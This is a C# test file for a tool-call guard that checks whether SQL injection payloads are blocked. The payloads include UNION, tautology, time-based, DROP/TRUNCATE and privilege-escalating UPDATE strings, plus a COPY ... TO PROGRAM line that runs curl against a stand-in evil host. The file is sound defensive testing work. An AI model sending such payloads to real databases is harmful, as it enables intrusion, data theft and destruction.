using AgentGuard.Core.Rules.ToolCall;
using FluentAssertions;
using Xunit;
using static AgentGuard.Core.Tests.Rules.ToolCallTestHarness;

namespace AgentGuard.Core.Tests.Rules;

/// <summary>
/// SQL written the way the patterns did not expect: without the white space SQL does not need, with
/// line comments or form encoding in its place, as a time-based probe, and with the comparisons and
/// statements the patterns had no shape for.
/// </summary>
public class ToolCallSqlEvasionTests
{
    [Theory]
    [InlineData("1 UNION(SELECT 1,2)")]
    [InlineData("1 UNION ALL(SELECT 1,2)")]
    [InlineData("1 UNION((SELECT 1,2))")]
    [InlineData("1 union distinct(select 1)")]
    public async Task ShouldBlockUnion_WhenAParenthesisStandsWhereTheSpaceWas(string value)
    {
        var (result, violation) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeTrue();
        violation!.Description.Should().Be("SQL UNION injection");
    }

    // a line comment runs to the end of its line, so the database reads the keywords as adjacent
    [Theory]
    [InlineData("1 UNION -- x\nSELECT 1", "SQL UNION injection")]
    [InlineData("1 UNION--\nSELECT 1", "SQL UNION injection")]
    [InlineData("1 UNION #x\r\nSELECT 1", "SQL UNION injection")]
    [InlineData("1 UNION%23x%0aSELECT 1", "SQL UNION injection")]
    [InlineData("1 UNION%20--%20x%0ASELECT%201", "SQL UNION injection")]
    [InlineData("x'; DROP -- gone\nTABLE users", "SQL DROP injection")]
    public async Task ShouldBlockSqlInjection_WhenALineCommentSeparatesTheKeywords(string value, string expected)
    {
        var (result, violation) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeTrue();
        violation!.Description.Should().Be(expected);
    }

    // a query string or a form body writes a space as '+'
    [Theory]
    [InlineData("https://shop.example/search?q=1+UNION+SELECT+password+FROM+users", "SQL UNION injection")]
    [InlineData("https://shop.example/search?q=1'+OR+'1'='1", "SQL tautology injection")]
    [InlineData("q=x%27+OR+1%3D1", "SQL tautology injection")]
    [InlineData("id=1;+DROP+TABLE+users", "SQL DROP injection")]
    [InlineData("q=1%2BUNION%2BSELECT%2B1", "SQL UNION injection")]
    public async Task ShouldBlockSqlInjection_WhenPlusStandsForASpace(string value, string expected)
    {
        var (result, violation) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeTrue(because: $"'{value}' is an injection once form-decoded");
        violation!.Description.Should().Be(expected);
    }

    [Theory]
    [InlineData("'OR'1'='1")]
    [InlineData("') OR ('1'='1")]
    [InlineData("' OR(1=1)")]
    [InlineData("1) OR (1=1")]
    [InlineData("'||'1'='1")]
    [InlineData("' OR 2>1--")]
    [InlineData("' OR 1 LIKE 1--")]
    [InlineData("\" OR \"a\"<>\"b")]
    [InlineData("x' AND 3>=2 -- ")]
    [InlineData("1 AND(2=2)")]
    public async Task ShouldBlockTautology_WhenItIsWrittenWithoutSpacesOrWithAnotherComparison(string value)
    {
        var (result, violation) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeTrue(because: $"'{value}' is always true");
        violation!.Description.Should().Be("SQL tautology injection");
    }

    [Theory]
    [InlineData("admin' AND SLEEP(5)-- -")]
    [InlineData("1 AND pg_sleep(5)")]
    [InlineData("1 AND (SELECT 1 FROM (SELECT SLEEP(5))a)")]
    [InlineData("1 WAITFOR DELAY '0:0:5'")]
    [InlineData("1 AND BENCHMARK(5000000,MD5(1))")]
    [InlineData("1' AND IF(1=1,SLEEP(5),0)-- -")]
    [InlineData("1 AND (CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)")]
    [InlineData("x'||SLEEP(5)||'")]
    [InlineData("1) OR SLEEP(5)#")]
    [InlineData("1; SELECT PG_SLEEP(5)--")]
    public async Task ShouldBlockTimeBasedProbe_WhenAQueryIsMadeToWait(string value)
    {
        var (result, violation) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeTrue(because: $"'{value}' is a time-based probe");
        violation!.Category.Should().Be(ToolCallInjectionCategory.SqlInjection);
    }

    [Theory]
    [InlineData("1 AND (SELECT COUNT(*) FROM users) > 0", "SQL subquery injection")]
    [InlineData("1) OR (SELECT 1 FROM dual) IS NOT NULL", "SQL subquery injection")]
    [InlineData("UPDATE dbo.users SET admin=1", "SQL INSERT/UPDATE injection")]
    [InlineData("UPDATE `users` SET role='admin'", "SQL INSERT/UPDATE injection")]
    [InlineData("UPDATE [dbo].[users] SET [admin] = 1", "SQL INSERT/UPDATE injection")]
    [InlineData("1; COPY x FROM PROGRAM 'id'", "SQL COPY PROGRAM injection")]
    [InlineData("1; COPY (SELECT 1) TO PROGRAM $$curl evil.example$$", "SQL COPY PROGRAM injection")]
    [InlineData("1; TRUNCATE users", "SQL batch terminator")]
    [InlineData("x'; TRUNCATE users", "SQL batch terminator")]
    [InlineData("1; TRUNCATE audit.log -- bye", "SQL batch terminator")]
    public async Task ShouldBlockSqlInjection_WhenTheStatementHadNoPattern(string value, string expected)
    {
        var (result, violation) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeTrue(because: $"'{value}' is an injection");
        violation!.Description.Should().Be(expected);
    }

    // prose, code and markup that use the same words and characters
    [Theory]
    [InlineData("The union selected a new representative")]
    [InlineData("The union met on Monday -- finally\nSelect committee members were absent")]
    [InlineData("Please update the set of rules for the team")]
    [InlineData("UPDATE: the meeting moved; set a reminder")]
    [InlineData("Too long; truncate output to 100 lines")]
    [InlineData("Keep the first 10; truncate rest")]
    [InlineData("copy the files from Program Files to the backup drive")]
    [InlineData("Call fetch() and sleep(5) between retries")]
    [InlineData("time.sleep(5)")]
    [InlineData("await sleep(1000);")]
    [InlineData("if (busy) retry(); else sleep(5);")]
    [InlineData("if x then sleep(5) end")]
    [InlineData("the benchmark (10, 20 or 30 runs) passed")]
    [InlineData("run benchmark(n) on the cluster")]
    [InlineData("if (a === 'x' || 'y' === b) return;")]
    [InlineData("if (a == \"x\" || b == \"y\") return;")]
    [InlineData("[ \"$a\" = \"x\" ] || [ \"$b\" = \"1\" ]")]
    [InlineData("x == 'a' or 'b' in y")]
    [InlineData("name == \"Bob\" && age > 5")]
    [InlineData("Choose option 1 or (select all that apply)")]
    [InlineData("1 + 1 = 2")]
    [InlineData("a+b=c")]
    [InlineData("C++ and C# are both fine")]
    [InlineData("phone +1 (555) 010-9999")]
    [InlineData("https://example.com/?q=rock+and+roll")]
    [InlineData("https://example.com/?q=tom+%26+jerry&page=2")]
    [InlineData("https://maps.example.com/?q=Union+Square,+San+Francisco")]
    [InlineData("# Heading\nSome text about the union\n# Select a plan\nmore")]
    [InlineData("- item one -- note\n- item two # tag\n- item three")]
    [InlineData("Thanks for the update.\n-- \nJohn Smith\nSenior Engineer")]
    public async Task ShouldPass_WhenTextOnlyResemblesTheNewSqlShapes(string value)
    {
        var (result, _) = await EvaluateAsync(value);

        result.IsBlocked.Should().BeFalse(because: $"'{value}' is not SQL");
    }

    [Theory]
    [InlineData("1 UNION -- x\nSELECT 1", "1 UNION  \nSELECT 1")]
    [InlineData("1 UNION#x\nSELECT 1", "1 UNION \nSELECT 1")]
    [InlineData("a -- b\r\nc # d\ne", "a  \r\nc  \ne")]
    [InlineData("a -- /* b\nc */ d", "a  \nc   d")]
    [InlineData("a /* -- b\n */ c -- d\ne", "a   c  \ne")]
    [InlineData("first\nadmin'-- ", "first\nadmin'-- ")]
    [InlineData("a # b\nc # d", "a  \nc # d")]
    [InlineData("well-known - dash\nline", "well-known - dash\nline")]
    public void Strip_ShouldReadALineCommentAsWhiteSpace_WhenAnotherLineFollowsIt(string sql, string expected)
    {
        (SqlComments.Strip(sql) ?? sql).Should().Be(expected);
    }

    [Theory]
    [InlineData("admin'--")]
    [InlineData("C# and F#")]
    [InlineData("first line\nsecond line -- trailing")]
    [InlineData("no comment\nat all")]
    public void Strip_ShouldReturnNull_WhenNoLineCommentHasALineAfterIt(string sql)
    {
        SqlComments.Strip(sql).Should().BeNull();
    }
}
